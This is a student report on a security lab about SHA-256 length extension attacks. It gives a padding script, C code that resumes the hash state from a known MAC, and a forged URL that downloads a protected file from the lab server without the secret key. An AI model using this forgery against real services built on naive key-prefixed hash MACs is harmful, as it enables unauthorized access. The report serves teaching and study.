# Lab 10 Report

This lab objective is to understand how the length extension attack works exploring how the concepts of Message Authentication Codes (MACs) is calculated using one-way hash using a key and message.
The lab explores how an attacker can intercept a client request, expand the message, and calculate a correct MAC without knowing the key.

## Solving the tasks

### Task 1: Send Request to List Files

**Objective:** Send a benign request to the server to see how the server responds to the request.

The main goal of this task is to understand how the server processes requests and generates MACs for authentication. By sending a benign request, we can observe the server's response and the MAC it generates.

#### Preparation

1. Start the containers and obtain a shell on the container.

```bash
docker-compose build  # Build the container image
docker-compose up     # Start the container

dockps
# Output: <container_id>  www-10.9.0.80

docksh <container_id>
```

Now we have a shell on the container and can run commands. We obtained the UIDs and the MACs from the `key.txt` file.

![UIDs and MACs](/docs/images/logbook10/list_uids.png)
_Figure 1: List of the UIDs and MACs in the key.txt file_

#### Procedure

1. Calculate the MAC

To calculate the MAC we will be using the following command:

```
echo -n "123456:myname=JohnDoe&uid=1001&lstcmd=1" | sha256sum
```

We need to use a chosen UID, key and a name. We decided to use the following values:

- uid: 1003
- key: 793zye
- myname: JoaoCova

```bash
echo -n "793zye:myname=JoaoCova&uid=1003&lstcmd=1" | sha256sum
```

The output is:

![MAC Calculation](/docs/images/logbook10/calculate_mac.png)
_Figure 2: MAC calculation result_

2. Construct the URL

With the MAC calculated, we can now construct the URL to send the request to the server. The URL format is as follows:

```
http://www.seedlab-hashlen.com/?myname=JoaoCova&uid=1003&lstcmd=1&mac=f90b62104c24e5b5565ce2aa28a805ac93ce605defb15066ec6438f4739a3da7
```

3. Send the request

Open a web browser and navigate to the constructed URL. The server responds with the list of files for the specified UID.

![Server Response Success](/docs/images/logbook10/web_page_success.png)
_Figure 3: Server response showing success message and list of files_

We can see a success message and the list of files within the directory.

4. Test with an invalid MAC

To verify the server's MAC validation, modify the MAC in the URL to an invalid value and resend the request. To make it invalid, we changed the last character of the MAC from '7' to '8'.

URL with invalid MAC:

```
http://www.seedlab-hashlen.com/?myname=JoaoCova&uid=1003&lstcmd=1&mac=f90b62104c24e5b5565ce2aa28a805ac93ce605defb15066ec6438f4739a3da8
```

The server responds with an error message.

![Server Response Failure](/docs/images/logbook10/web_page_error.png)
_Figure 4: Server response showing error message due to invalid MAC_

We can see an error message indicating that the MAC is invalid.

5. Send a download command to the server

To demonstrate downloading a file, send a request to download "secret.txt" for the same UID.

First, calculate the MAC for the download command. The message now includes the additional parameter `&download=secret.txt`.

```bash
echo -n "793zye:myname=JoaoCova&uid=1003&lstcmd=1&download=secret.txt" | sha256sum
```

The calculated MAC is: d68cdc21748f9d4bf18ef52891cc5466b96c8a589550f3ea4cb0568852617461

Construct the URL with the download parameter:

```
http://www.seedlab-hashlen.com/?myname=JoaoCova&uid=1003&lstcmd=1&download=secret.txt&mac=d68cdc21748f9d4bf18ef52891cc5466b96c8a589550f3ea4cb0568852617461
```

Send the request via a web browser. The server responds with the content of the secret.txt file.

![Successful download command](/docs/images/logbook10/download_command1.jpg)
_Figure 5: Server response displaying the content of secret.txt_



### Task 2: Create Padding

**Objective:** Compute the padding for the message used in Task 1 according to the SHA-256 specification.

According to the lab specification (Section 3.2), SHA-256 pads messages to a multiple of 64 bytes using the following structure:
1. One byte `0x80` (`\x80`);
2. Zero or more `0x00` bytes;
3. An 8-byte big-endian field encoding the original message length in **bits**.

We compute the padding for the message used in Task 1:
```
M = "793zye:myname=JoaoCova&uid=1003&lstcmd=1"
```

#### Computation

- Length of `M`: **40 bytes** _(see image bellow)_
- Bit-length: `40 × 8 = 320 = 0x140`
- Required padding length: `64 − 40 = 24 bytes`
  - `0x80` → 1 byte
  - Zeros → `24 − 1 − 8 = 15` bytes
  - Length field → `0x0000000000000140` (big-endian)

![Message Length Verification](/docs/images/logbook10/padding_wc.png)
_Figure 6: Verification of the message length using the `wc -c` command, confirming 40 bytes_



We used the following Python script `padding.py` to automate and confirm the calculation.

``` python
#!/usr/bin/env python3
import struct

# === CONFIGURE THESE ===
KEY = "793zye"
NAME = "JoaoCova"
UID = "1003"

# =======================
message = f"{KEY}:myname={NAME}&uid={UID}&lstcmd=1"
msg_bytes = message.encode()
msg_len_bytes = len(msg_bytes)
msg_len_bits = msg_len_bytes * 8

print(f"Message: '{message}'")
print(f"Length: {msg_len_bytes} bytes ({msg_len_bits} bits = 0x{msg_len_bits:X})")

# --- Compute SHA-256 padding ---
pad = b'\x80'                                        # Step 1
zeros_needed = (64 - (1 + 8) - msg_len_bytes) % 64   # Step 2
pad += b'\x00' * zeros_needed
pad += struct.pack('>Q', msg_len_bits)               # Step 3

# Output formats
hex_raw = pad.hex()
url_encoded = ''.join(f'%{b:02X}' for b in pad)
escape_raw = ''.join(f'\\x{b:02x}' for b in pad)

print(f"Padding (raw, {len(pad)} bytes): {hex_raw}")
print(f"Padding (\\xXX format): {escape_raw}")
print(f"Padding (URL-encoded): {url_encoded}")

# Validation
total = msg_len_bytes + len(pad)
print(f"Padded length: {total} bytes → {'OK (multiple of 64)' if total % 64 == 0 else ' ERROR'}")
```


#### Results

![Padding Calculation Script Output](/docs/images/logbook10/padding_script.png)
_Figure 7: Output of the padding.py script_


| Format | Value |
|--------|-------|
| **Raw (hex)** | `800000000000000000000000000000000000000000000140` |
| **`\xXX` format** | `\x80\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x40` |
| **URL-encoded** | `%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%01%40` |

**Validation**: `40 + 24 = 64 bytes` → exactly one SHA-256 block.


### Task 3: The Length Extension Attack

**Objective:** Demonstrate the length extension attack by forging a valid MAC for an extended message without knowing the secret key. Using the MAC from Task 1 and the padding from Task 2, append a download command to the original request and compute a new valid MAC.

In a length extension attack, an attacker who knows a valid message M and its MAC can append additional data to M (after proper padding) and compute the MAC for the extended message using the internal hash state, without needing the key.

#### Strategy

The key insight is that SHA-256's Merkle-Damgård construction allows resuming the hash from a known state. The original MAC represents the hash state after processing `key + original_message + padding`. By setting the SHA-256 context to this state and appending `&download=secret.txt`, we compute `SHA-256(key + original_message + padding + &download=secret.txt)` without the key. To make the server see this extended message, we embed the padding into the URL's `lstcmd` parameter (via URL-encoding), so the decoded query becomes `original_message + padding + &download=secret.txt`. This tricks the server into validating the MAC for the extended input, allowing unauthorized actions like downloading the file.

#### Preparation

1. **Obtain the MAC from Task 1:** We use the MAC `f90b62104c24e5b5565ce2aa28a805ac93ce605defb15066ec6438f4739a3da7` calculated for the original message `793zye:myname=JoaoCova&uid=1003&lstcmd=1`.

2. **Use the padding from Task 2:** The padding for the original message is `%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%01%40`.

3. **Adapt the length_ext.c program:** Modify the provided code to set the SHA-256 internal state to the hash values from the original MAC, then append the additional message `&download=secret.txt`.

The adapted C code is as follows:

```c
#include <stdio.h>
#include <arpa/inet.h>
#include <openssl/sha.h>

int main(int argc, const char *argv[]) {
  int i;
  unsigned char buffer[SHA256_DIGEST_LENGTH];
  SHA256_CTX c;
  SHA256_Init(&c);
  for (i = 0; i < 64; i++) SHA256_Update(&c, "*", 1);

  // MAC of the original message M (padded)
  c.h[0] = htole32(0xf90b6210);
  c.h[1] = htole32(0x4c24e5b5);
  c.h[2] = htole32(0x565ce2aa);
  c.h[3] = htole32(0x28a805ac);
  c.h[4] = htole32(0x93ce605d);
  c.h[5] = htole32(0xefb15066);
  c.h[6] = htole32(0xec6438f4);
  c.h[7] = htole32(0x739a3da7);

  // Append additional message
  SHA256_Update(&c, "&download=secret.txt", 20);
  SHA256_Final(buffer, &c);

  for(i = 0; i < 32; i++) {
    printf("%02x", buffer[i]);
  }

  printf("\n");
  return 0;
}
```

#### Procedure

1. **Compile the program:**

```bash
gcc length_ext.c -o length_ext -lcrypto
```

2. **Run the program to compute the new MAC:**

```bash
./length_ext
```

The output is the new MAC: `802577375419a7573ca387da8848a271028d3a5fe6306bf458731871b526efa1`

3. **Construct the forged URL:**

The forged URL consists of:
- The original request: `http://www.seedlab-hashlen.com/?myname=JoaoCova&uid=1003&lstcmd=1`
- The padding: `%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%01%40`
- The additional command: `&download=secret.txt`
- The new MAC: `&mac=802577375419a7573ca387da8848a271028d3a5fe6306bf458731871b526efa1`

Full URL:

```
http://www.seedlab-hashlen.com/?myname=JoaoCova&uid=1003&lstcmd=1%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%01%40&download=secret.txt&mac=802577375419a7573ca387da8848a271028d3a5fe6306bf458731871b526efa1
```

4. **Send the request:** Open the URL in a web browser.

#### Results

The server accepts the forged request and returns the content of `secret.txt`, demonstrating that the length extension attack successfully forged a valid MAC without knowing the secret key.

![Container log for Task 3](/docs/images/logbook10/container_log_task3.jpg)
_Figure 8: Container log showing the forged request being processed_

![Successful download via length extension attack](/docs/images/logbook10/task3_success.jpg)
_Figure 9: Server response displaying the content of secret.txt using the forged MAC_

Note that the forged URL only downloads the file content without listing the directory files, unlike the legitimate request in Task 1. This occurs because the injected padding corrupts the `lstcmd` parameter value during URL decoding, preventing the server from recognizing it as a valid list command (`lstcmd=1`), while still allowing the download due to the valid MAC. For example, in the forged URL, `lstcmd` decodes to `"1\x80\x00\x00..."` (where `\x80` is the padding start byte), which does not match `"1"`, so the list action is skipped.

#### Verification of the Forged MAC

To prove that the forged MAC is equivalent to a legitimate MAC for the extended message, we can compute `SHA-256(key + extended_message)` directly using the key (now that we have it for verification). This simulates what the server does for MAC validation:

```bash
printf '793zye:myname=JoaoCova&uid=1003&lstcmd=1\x80\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x40&download=secret.txt' | sha256sum
```

Output: `802577375419a7573ca387da8848a271028d3a5fe6306bf458731871b526efa1`

This matches the MAC from the C code, confirming the attack successfully forges a valid MAC for the extended request without needing the key during the forgery process.

## Conclusion

This attack exploits the vulnerability in hash-based MACs when the hash function allows length extension, allowing an attacker to extend authenticated messages without the key.

